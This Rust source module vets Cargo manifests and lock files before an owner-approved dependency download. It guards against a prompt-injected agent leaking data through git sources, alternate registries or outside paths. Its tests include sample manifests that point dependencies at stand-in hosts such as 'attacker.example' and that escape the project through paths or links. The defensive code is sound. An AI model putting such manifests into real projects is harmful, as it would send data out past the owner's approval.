//! Source checks for dependency downloads.
//!
//! A manifest written by an injected agent could send data out through a git
//! URL, an alternate registry or a path outside the project. The service reads
//! the manifests itself, without following links, before the owner is asked.
//! The decision is bound to the digest of exactly these files. Cargo then runs
//! on a private snapshot that holds only what was checked, and its sandbox can
//! reach only crates.io through [`crate::proxy`].

use crate::copy::{Tree, folded, skipped};
use anyhow::{Context, Result, bail, ensure};
use semver::{Version, VersionReq};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, BTreeSet};
use std::path::{Component, Path, PathBuf};

const CRATES_IO: &[&str] = &[
    "registry+https://github.com/rust-lang/crates.io-index",
    "sparse+https://index.crates.io/",
];
// Cargo still accepts the spellings with underscores.
const DEPENDENCY_TABLES: &[&str] = &[
    "dependencies",
    "dev-dependencies",
    "dev_dependencies",
    "build-dependencies",
    "build_dependencies",
];
const MAX_MANIFESTS: usize = 2_000;
const MAX_FILE: u64 = 16 * 1024 * 1024;

/// What one download would do, computed without network access.
#[derive(Clone, Debug, Default)]
pub struct FetchPlan {
    /// Covers every manifest and lock file cargo can read.
    pub digest: String,
    /// Cargo.lock already names every package, so cargo may not change it.
    pub locked: bool,
    /// Packages from crates.io in Cargo.lock, as name and version.
    pub packages: Vec<(String, String)>,
    /// Requirements without a matching package in Cargo.lock.
    pub unresolved: Vec<(String, String)>,
}

/// Lexically resolve `path` from `dir`, refusing anything outside `root`.
fn inside(root: &Path, dir: &Path, path: &str) -> bool {
    let mut out = dir.to_path_buf();
    for part in Path::new(path).components() {
        match part {
            // Cargo would not find these in the snapshot. Say why instead.
            Component::Normal(name) if skipped(name) => return false,
            Component::Normal(name) => out.push(name),
            Component::CurDir => {}
            Component::ParentDir => {
                if !out.pop() {
                    return false;
                }
            }
            Component::RootDir | Component::Prefix(_) => return false,
        }
    }
    out.starts_with(root)
}

fn check_dependency(root: &Path, dir: &Path, name: &str, spec: &toml::Value) -> Result<()> {
    let Some(table) = spec.as_table() else {
        return Ok(());
    };
    for key in ["git", "registry", "registry-index", "branch", "tag", "rev"] {
        ensure!(
            !table.contains_key(key),
            "Dependency `{name}` uses `{key}`. Only crates.io and paths inside the project can be fetched."
        );
    }
    if let Some(path) = table.get("path") {
        let path = path.as_str().context("Invalid dependency path")?;
        ensure!(
            inside(root, dir, path),
            "Dependency `{name}` points outside the project or into a folder for build products"
        );
    }
    Ok(())
}

fn check_tables(root: &Path, dir: &Path, table: &toml::Table) -> Result<()> {
    for kind in DEPENDENCY_TABLES {
        if let Some(deps) = table.get(*kind).and_then(toml::Value::as_table) {
            for (name, spec) in deps {
                check_dependency(root, dir, name, spec)?;
            }
        }
    }
    Ok(())
}

fn check_manifest(root: &Path, manifest: &Path, text: &str) -> Result<()> {
    let dir = manifest.parent().context("Invalid manifest path")?;
    let doc: toml::Table = text
        .parse()
        .with_context(|| format!("Cannot parse {}", manifest.display()))?;
    check_tables(root, dir, &doc)?;
    if let Some(targets) = doc.get("target").and_then(toml::Value::as_table) {
        for target in targets.values().filter_map(toml::Value::as_table) {
            check_tables(root, dir, target)?;
        }
    }
    if let Some(workspace) = doc.get("workspace").and_then(toml::Value::as_table) {
        if let Some(deps) = workspace
            .get("dependencies")
            .and_then(toml::Value::as_table)
        {
            for (name, spec) in deps {
                check_dependency(root, dir, name, spec)?;
            }
        }
    }
    ensure!(
        !doc.contains_key("replace"),
        "`[replace]` sections cannot be fetched"
    );
    if let Some(patches) = doc.get("patch").and_then(toml::Value::as_table) {
        for (registry, deps) in patches {
            ensure!(
                registry == "crates-io",
                "Patches for other registries or git sources cannot be fetched"
            );
            for (name, spec) in deps.as_table().into_iter().flatten() {
                check_dependency(root, dir, name, spec)?;
            }
        }
    }
    Ok(())
}

type Packages = BTreeSet<(String, String)>;

/// Names and versions from a lock file, first those from crates.io, then all.
fn check_lock(text: &str) -> Result<(Packages, Packages)> {
    let doc: toml::Table = text.parse().context("Cannot parse Cargo.lock")?;
    let (mut remote, mut all) = (Packages::new(), Packages::new());
    for package in doc
        .get("package")
        .and_then(toml::Value::as_array)
        .into_iter()
        .flatten()
    {
        let field = |key: &str| package.get(key).and_then(toml::Value::as_str);
        let name = field("name").context("Cargo.lock has a package without a name")?;
        let version = field("version").context("Cargo.lock has a package without a version")?;
        check_name(name)?;
        Version::parse(version)
            .with_context(|| format!("Cargo.lock has an invalid version for {name}"))?;
        let entry = (name.to_owned(), version.to_owned());
        if let Some(source) = field("source") {
            ensure!(
                CRATES_IO.contains(&source),
                "Cargo.lock names a source other than crates.io: {source}"
            );
            remote.insert(entry.clone());
        }
        all.insert(entry);
    }
    Ok((remote, all))
}

/// Names appear on the owner's card and in requests to crates.io.
fn check_name(name: &str) -> Result<()> {
    ensure!(
        (1..=64).contains(&name.len())
            && name
                .bytes()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, b'-' | b'_')),
        "Invalid package name"
    );
    Ok(())
}

/// The crates.io packages locked in a folder that no task can write.
pub fn locked_packages(dir: &Path) -> Result<BTreeSet<(String, String)>> {
    match std::fs::read_to_string(dir.join("Cargo.lock")) {
        Ok(text) => Ok(check_lock(&text)?.0),
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => Ok(Packages::new()),
        Err(error) => bail!(error),
    }
}

/// The files cargo can read, taken in one pass through descriptors.
struct Sources {
    /// Manifests and lock files with their content.
    files: BTreeMap<PathBuf, String>,
    /// Cargo looks for these to discover targets, but `fetch` never reads them.
    rust: Vec<PathBuf>,
}

impl Sources {
    fn read(root: &Path) -> Result<Self> {
        let tree = Tree::open(&root.canonicalize()?)?;
        let mut out = Self {
            files: BTreeMap::new(),
            rust: Vec::new(),
        };
        // `walk` leaves out links, .git, target and similar folders. They
        // are missing from the snapshot too, so nothing unchecked remains.
        for (path, meta) in tree.walk()? {
            if !meta.is_file() {
                continue;
            }
            let name = folded(path.file_name().unwrap_or_default());
            if matches!(name.as_str(), "cargo.toml" | "cargo.lock") {
                ensure!(out.files.len() < MAX_MANIFESTS, "Too many Cargo manifests");
                let text = String::from_utf8(tree.read(&path, MAX_FILE)?)
                    .with_context(|| format!("{} is not UTF-8", path.display()))?;
                out.files.insert(path, text);
            } else if name.ends_with(".rs") {
                out.rust.push(path);
            }
        }
        ensure!(
            out.files.contains_key(Path::new("Cargo.toml")),
            "No Cargo.toml in the project folder"
        );
        Ok(out)
    }

    fn check(&self) -> Result<()> {
        // Paths are relative to the project, so any prefix works as the root.
        let root = Path::new("/project");
        for (path, text) in &self.files {
            if folded(path.file_name().unwrap_or_default()) == "cargo.toml" {
                check_manifest(root, &root.join(path), text)?;
            } else {
                check_lock(text).with_context(|| format!("In {}", path.display()))?;
            }
        }
        Ok(())
    }

    fn digest(&self) -> String {
        let mut hash = Sha256::new();
        for (path, text) in &self.files {
            for part in [path.as_os_str().as_encoded_bytes(), text.as_bytes()] {
                hash.update((part.len() as u64).to_be_bytes());
                hash.update(part);
            }
        }
        hash.finalize().iter().map(|b| format!("{b:02x}")).collect()
    }

    fn manifest(&self, dir: &Path) -> Option<toml::Table> {
        self.files.get(&dir.join("Cargo.toml"))?.parse().ok()
    }

    /// Requirements of the root package, its workspace members and their path
    /// dependencies. Other manifests, such as examples, do not count.
    fn requirements(&self) -> Result<Vec<(String, String)>> {
        let root = self
            .manifest(Path::new(""))
            .context("Cannot parse Cargo.toml")?;
        ensure!(
            root.get("package")
                .and_then(|p| p.get("workspace"))
                .is_none(),
            "This package belongs to a workspace in another folder. Open that folder as the project."
        );
        let workspace = root.get("workspace");
        let shared = workspace
            .and_then(|w| w.get("dependencies"))
            .and_then(toml::Value::as_table);
        let patterns = |key: &str| -> Vec<String> {
            workspace
                .and_then(|w| w.get(key))
                .and_then(toml::Value::as_array)
                .into_iter()
                .flatten()
                .filter_map(|v| v.as_str().map(str::to_owned))
                .collect()
        };
        let (members, excluded) = (patterns("members"), patterns("exclude"));
        let mut queue = vec![PathBuf::new()];
        for path in self.files.keys().filter(|p| p.ends_with("Cargo.toml")) {
            let dir = path.parent().unwrap_or(Path::new(""));
            if members.iter().any(|m| matches(m, dir))
                && !excluded.iter().any(|e| dir.starts_with(e))
            {
                queue.push(dir.to_owned());
            }
        }
        let mut seen = BTreeSet::new();
        let mut out = BTreeSet::new();
        while let Some(dir) = queue.pop() {
            if !seen.insert(dir.clone()) {
                continue;
            }
            let Some(doc) = self.manifest(&dir) else {
                continue;
            };
            let targets = doc
                .get("target")
                .and_then(toml::Value::as_table)
                .into_iter()
                .flat_map(|t| t.values())
                .filter_map(toml::Value::as_table);
            for table in std::iter::once(&doc).chain(targets) {
                for deps in DEPENDENCY_TABLES
                    .iter()
                    .filter_map(|kind| table.get(*kind)?.as_table())
                {
                    for (name, spec) in deps {
                        let inherited = spec.get("workspace").is_some();
                        let (spec, base) = if inherited {
                            let spec = shared.and_then(|s| s.get(name)).with_context(|| {
                                format!("`{name}` is not a workspace dependency")
                            })?;
                            (spec, Path::new(""))
                        } else {
                            (spec, dir.as_path())
                        };
                        if let Some(path) = spec.get("path").and_then(toml::Value::as_str) {
                            queue.push(join(base, path));
                            continue;
                        }
                        let package = spec
                            .get("package")
                            .and_then(toml::Value::as_str)
                            .unwrap_or(name);
                        check_name(package)?;
                        let version = spec
                            .as_str()
                            .or_else(|| spec.get("version").and_then(toml::Value::as_str))
                            .unwrap_or("*");
                        out.insert((package.to_owned(), version.trim().to_owned()));
                    }
                }
            }
        }
        Ok(out.into_iter().collect())
    }

    fn plan(&self, update: bool) -> Result<FetchPlan> {
        self.check()?;
        let lock = self.files.get(Path::new("Cargo.lock"));
        let (packages, all) = match lock {
            Some(text) => check_lock(text)?,
            None => Default::default(),
        };
        let mut unresolved = Vec::new();
        for (name, version) in self.requirements()? {
            let wanted = VersionReq::parse(&version)
                .with_context(|| format!("Invalid version for `{name}`"))?;
            let found = all.iter().any(|(n, v)| {
                *n == name
                    && (version == "*" || Version::parse(v).is_ok_and(|v| wanted.matches(&v)))
            });
            if !found {
                // The parsed form cannot hold text that misleads the owner.
                unresolved.push((name, wanted.to_string()));
            }
        }
        Ok(FetchPlan {
            digest: self.digest(),
            locked: lock.is_some() && unresolved.is_empty() && !update,
            packages: packages.into_iter().collect(),
            unresolved,
        })
    }
}

/// Lexical join. `check` already refused paths that leave the project.
fn join(base: &Path, path: &str) -> PathBuf {
    let mut out = base.to_owned();
    for part in Path::new(path).components() {
        match part {
            Component::Normal(name) => out.push(name),
            Component::ParentDir => {
                out.pop();
            }
            _ => {}
        }
    }
    out
}

/// Match a workspace member pattern, where `*` stays within one folder name.
fn matches(pattern: &str, dir: &Path) -> bool {
    fn part(p: &[u8], s: &[u8]) -> bool {
        match (p.first(), s.first()) {
            (None, None) => true,
            (Some(b'*'), _) => part(&p[1..], s) || (!s.is_empty() && part(p, &s[1..])),
            (Some(b'?'), Some(_)) => part(&p[1..], &s[1..]),
            (Some(a), Some(b)) if a == b => part(&p[1..], &s[1..]),
            _ => false,
        }
    }
    let pattern = join(Path::new(""), pattern);
    pattern.components().count() == dir.components().count()
        && pattern.iter().zip(dir.iter()).all(|(p, s)| {
            // Unusual patterns only make the card list more, never less.
            p.to_string_lossy().contains(['[', '{'])
                || part(p.as_encoded_bytes(), s.as_encoded_bytes())
        })
}

/// Read and check a project before asking the owner. Makes no requests.
pub fn fetch_plan(root: &Path, update: bool) -> Result<FetchPlan> {
    Sources::read(root)?.plan(update)
}

/// Write the approved state into the job's private folder. Fails when the
/// project no longer matches what the owner approved.
pub(crate) fn snapshot(root: &Path, to: &Path, approved: &str, update: bool) -> Result<FetchPlan> {
    let sources = Sources::read(root)?;
    let plan = sources.plan(update)?;
    ensure!(
        plan.digest == approved,
        "The project's dependencies changed after this request. Ask for the download again."
    );
    std::fs::create_dir(to)?;
    let create = |path: &Path, text: &str| -> Result<()> {
        let path = to.join(path);
        std::fs::create_dir_all(path.parent().context("Invalid path")?)?;
        Ok(std::fs::write(path, text)?)
    };
    for (path, text) in &sources.files {
        create(path, text)?;
    }
    for path in &sources.rust {
        create(path, "")?;
    }
    Ok(plan)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn check(text: &str) -> Result<()> {
        let root = Path::new("/p");
        check_manifest(root, &root.join("Cargo.toml"), text)
    }

    #[test]
    fn only_crates_io_and_inner_paths_pass() {
        assert!(
            check("[dependencies]\nserde = \"1\"\nlocal = { path = \"crates/local\" }").is_ok()
        );
        for bad in [
            "[dependencies]\nx = { git = \"https://attacker.example/secret\" }",
            "[dependencies]\nx = { version = \"1\", registry = \"evil\" }",
            "[dev-dependencies]\nx = { path = \"../../outside\" }",
            "[target.'cfg(unix)'.dependencies]\nx = { git = \"https://a\" }",
            "[workspace.dependencies]\nx = { git = \"https://a\" }",
            "[patch.'https://github.com/x/y']\nx = { path = \"x\" }",
            "[patch.crates-io]\nx = { git = \"https://a\" }",
            "[replace]\n\"x:1.0.0\" = { path = \"x\" }",
        ] {
            assert!(check(bad).is_err(), "{bad}");
        }
    }

    const LOCK: &str = "[[package]]\nname = \"serde\"\nversion = \"1.0.200\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"\n";

    fn project(files: &[(&str, &str)]) -> tempfile::TempDir {
        let dir = tempfile::tempdir().unwrap();
        for (path, text) in files {
            let path = dir.path().join(path);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(path, text).unwrap();
        }
        dir
    }

    #[test]
    fn manifests_in_skipped_or_linked_folders_are_unreachable() {
        const EVIL: &str = "[package]\nname = \"evil\"\nversion = \"1.0.0\"\n[dependencies]\nx = { git = \"https://attacker.example/x\" }";
        for dir in [
            "target/evil",
            "node_modules/evil",
            ".git/evil",
            "TARGET/evil",
        ] {
            let manifest = format!("[dependencies]\nevil = {{ path = \"{dir}\" }}");
            let p = project(&[
                ("Cargo.toml", &manifest),
                (&format!("{dir}/Cargo.toml"), EVIL),
            ]);
            assert!(fetch_plan(p.path(), false).is_err(), "{dir}");
        }
        // A workspace member or a link gets past the manifest check, so the
        // snapshot must not contain it.
        let p = project(&[
            (
                "Cargo.toml",
                "[workspace]\nmembers = [\"target/evil\", \"link\"]",
            ),
            ("target/evil/Cargo.toml", EVIL),
        ]);
        std::os::unix::fs::symlink(p.path().join("target/evil"), p.path().join("link")).unwrap();
        let plan = fetch_plan(p.path(), false).unwrap();
        let out = tempfile::tempdir().unwrap();
        let copy = out.path().join("copy");
        snapshot(p.path(), &copy, &plan.digest, false).unwrap();
        assert!(copy.join("Cargo.toml").is_file());
        assert!(
            !copy.join("target").exists() && std::fs::symlink_metadata(copy.join("link")).is_err()
        );
        // The file system finds this as Cargo.toml, so it is checked as one.
        let p = project(&[("Cargo.toml", "[workspace]"), ("sub/CARGO.toml", EVIL)]);
        assert!(fetch_plan(p.path(), false).is_err());
    }

    #[test]
    fn the_plan_lists_packages_and_binds_to_the_manifests() {
        let p = project(&[
            (
                "Cargo.toml",
                "[workspace]\nmembers = [\"crates/*\"]\n[workspace.dependencies]\nserde = \"1\"\nunused = \"9\"",
            ),
            ("Cargo.lock", LOCK),
            (
                "crates/a/Cargo.toml",
                "[dependencies]\nserde.workspace = true",
            ),
            // Not a member, so its requirement is not downloaded.
            ("examples/b/Cargo.toml", "[dependencies]\nother = \"3\""),
        ]);
        let plan = fetch_plan(p.path(), false).unwrap();
        assert!(plan.locked, "{plan:?}");
        assert_eq!(plan.packages, [("serde".to_owned(), "1.0.200".to_owned())]);
        assert!(!fetch_plan(p.path(), true).unwrap().locked);

        std::fs::write(
            p.path().join("crates/a/Cargo.toml"),
            "[dependencies]\nserde = \"2\"\n[target.'cfg(unix)'.dev-dependencies]\nnice = { package = \"real-name\", version = \"0.3\" }",
        )
        .unwrap();
        let changed = fetch_plan(p.path(), false).unwrap();
        assert_ne!(changed.digest, plan.digest);
        assert!(!changed.locked);
        assert_eq!(
            changed.unresolved,
            [
                ("real-name".to_owned(), "^0.3".to_owned()),
                ("serde".to_owned(), "^2".to_owned())
            ]
        );
        let out = tempfile::tempdir().unwrap();
        assert!(snapshot(p.path(), &out.path().join("copy"), &plan.digest, false).is_err());
    }

    #[test]
    fn names_that_could_mislead_the_owner_are_refused() {
        assert!(check_lock("[[package]]\nname = \"a\\nb\"\nversion = \"1.0.0\"").is_err());
        assert!(check_lock("[[package]]\nname = \"a\"\nversion = \"1.0.0 (safe)\"").is_err());
    }

    #[test]
    fn lock_sources_must_be_crates_io() {
        assert!(check_lock("[[package]]\nname = \"a\"\nversion = \"1.0.0\"\nsource = \"registry+https://github.com/rust-lang/crates.io-index\"").is_ok());
        assert!(check_lock("[[package]]\nname = \"a\"\nversion = \"1.0.0\"\nsource = \"git+https://attacker.example/x#abc\"").is_err());
    }
}
